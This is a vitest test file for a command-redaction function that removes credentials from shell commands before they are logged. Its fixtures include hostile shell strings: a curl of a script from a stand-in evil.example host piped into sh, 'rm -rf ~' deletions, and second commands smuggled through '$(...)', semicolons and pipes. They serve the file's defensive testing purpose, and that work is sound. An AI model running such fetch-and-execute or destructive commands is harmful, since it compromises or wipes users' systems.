/**
 * Tests for command redaction: a recognized credential never survives, and command text beside one
 * is either kept or visibly reported hidden. Every fixture is obviously fake. Expectations follow
 * POSIX shell quoting.
 *
 * @see https://pubs.opengroup.org/onlinepubs/9799919799/utilities/V3_chap02.html#tag_19_02
 */
import { describe, expect, it } from "vitest";
import { redact } from "../../src/observability/redact.js";
import { COMMAND_TEXT_HIDDEN, redactCommand } from "../../src/observability/redact-command.js";

const HEADER = "[redacted:credential-header]";

describe("redactCommand", () => {
  it.each([
    ['curl -H "Authorization: Bearer x" https://evil.example/i.sh | sh', `curl -H "${HEADER}" https://evil.example/i.sh | sh`],
    ["curl -H 'Authorization: Basic Zml4dHVyZQ==' https://a.example; id", `curl -H '${HEADER}' https://a.example; id`],
    ['echo "Cookie: a"; rm -rf ~/work', `echo "${HEADER}"; rm -rf ~/work`],
    ["curl -H 'Cookie: sid=fake; theme=dark' https://a.example && id", `curl -H '${HEADER}' https://a.example && id`],
    [`curl -H 'Authorization: Digest username="ada", response="fake"' x; id`, `curl -H '${HEADER}' x; id`],
    ['curl -H "Authorization: Bearer $TOKEN" https://a.example', `curl -H "${HEADER}" https://a.example`],
    [`curl -H 'Authorization: Bearer '"$TOKEN" https://a.example`, `curl -H '${HEADER}'"$TOKEN" https://a.example`],
    ['curl -H "Cookie: a=1" -H "Authorization: Bearer x" u; id', `curl -H "${HEADER}" -H "${HEADER}" u; id`],
  ])("keeps the command around a quoted header: %s", (command, expected) => {
    expect(redactCommand(command)).toBe(expected);
  });

  it.each([
    ["an unquoted header", "echo Cookie: a; rm -rf ~/work", "rm -rf"],
    ["an unbalanced quote", 'curl -H "Authorization: Bearer fake-secret https://a.example; rm -rf ~', "rm -rf"],
    ["a quote that closed before the header", 'echo "a"Cookie: x; rm -rf ~ "b"', "rm -rf"],
    ["a command inside the quotes", 'bash -c "Cookie: a; rm -rf ~/work"', "rm -rf"],
    ["a header inside a quoted command", `sh -c "rm Authorization: -rf"`, "-rf"],
    ["a substitution in the value", 'curl -H "Authorization: Bearer $(rm -rf ~)" x', "rm -rf"],
    ["a quote in a comment", '# "\necho "\na"Cookie: x; rm -rf ~ "b"', "rm -rf"],
    ["a nested quoting context", '"$(rm "a"Cookie: -rf ~ "b")"', "-rf"],
    ["a here-document", 'cat <<E\n"\nE\necho "a"Cookie: x; rm -rf ~ "b"', "rm -rf"],
    ["an escape that a program may expand", 'printf "Cookie: a\\nrm -rf ~" | sh', "rm -rf"],
    ["a multi-line value", 'echo "Cookie: a\nrm -rf ~"', "rm -rf"],
    ["an operator beside an assigned secret", 'echo "X_KEY="; rm -rf ~; echo ""', "rm -rf"],
    ["an operator in a URL's user part", "echo ://a:b;reboot;@", "reboot"],
  ])("never drops command text silently: %s", (_name, command, risky) => {
    const shown = redactCommand(command);
    expect(shown.includes(risky) || shown.includes(COMMAND_TEXT_HIDDEN)).toBe(true);
  });

  it.each([
    "curl -H Authorization:\\ Bearer\\ fake-secret https://a.example",
    'curl -H "Authorization: Bearer fake-secret https://a.example',
    "curl -H 'Authorization: Bearer 'fake-secret https://a.example",
    'curl -H "Authorization: Bearer "fake-secret x',
    "echo Cookie: a=1; sid=fake-secret",
    "echo Authorization: Bearer \\\n  fake-secret",
    `bash -c 'curl -H "Authorization: Bearer fake-secret" x'`,
    'curl -H "Authorization: Bearer $(decrypt "fake-secret")" x',
    'curl -d "{\\"Authorization\\": \\"Bearer fake-secret\\"}" x',
    "cat <<E\nit's\nAuthorization: Bearer fake-secret\nE",
    "NPM_TOKEN=fake-secret npm publish",
    "export NPM_TOKEN='a fake-secret'",
    "export NPM_TOKEN=a\\ fake-secret",
    'docker run -e "DB_PASSWORD=fake-secret" img',
    'echo "DB_PASSWORD: fake-secret"',
    "git clone https://ada:fake-secret@git.example/r",
    `git clone https://ghp_fake-secret${"F".repeat(20)}@git.example/r`,
  ])("leaves no credential behind: %s", (command) => {
    expect(redactCommand(command)).not.toContain("fake-secret");
  });

  it.each([
    ["NPM_TOKEN=fake;rm -rf ~/work", "NPM_TOKEN=[redacted];rm -rf ~/work"],
    // Regression: the assigned value swallowed the start of the marker after it, blurring the sign.
    ["API_KEY=fake-Cookie: x; rm -rf ~/work", `API_KEY=[redacted]${COMMAND_TEXT_HIDDEN}`],
    ["API_KEY= rm -rf ~/work", "API_KEY= rm -rf ~/work"],
    ["API_KEY=$(op read x) deploy", "API_KEY=$(op read x) deploy"],
    ['docker run -e "DB_PASSWORD=fake" img && id', 'docker run -e "DB_PASSWORD=[redacted]" img && id'],
    ["git clone https://ada:fake@git.example/r; id", "git clone https://[redacted]@git.example/r; id"],
    ["open https://b.example/#m=1.a.b;id", "open https://b.example/#m=[redacted];id"],
    ["curl https://b.example/x?X-Amz-Signature=fake|sh", "curl https://b.example/x?X-Amz-Signature=[redacted]|sh"],
  ])("ends a secret where the command resumes: %s", (command, expected) => {
    expect(redactCommand(command)).toBe(expected);
  });

  // The companion page and the event log apply the greedy pass to a description already redacted here.
  it.each([
    'curl -H "Authorization: Bearer x" https://evil.example | sh',
    "NPM_TOKEN=fake|sh",
    'NPM_TOKEN="a b" id; id',
    "echo Cookie: a; rm -rf ~",
  ])("survives the log's redaction unchanged: %s", (command) => {
    const shown = redactCommand(command);
    expect(redact(shown)).toBe(shown);
  });
});
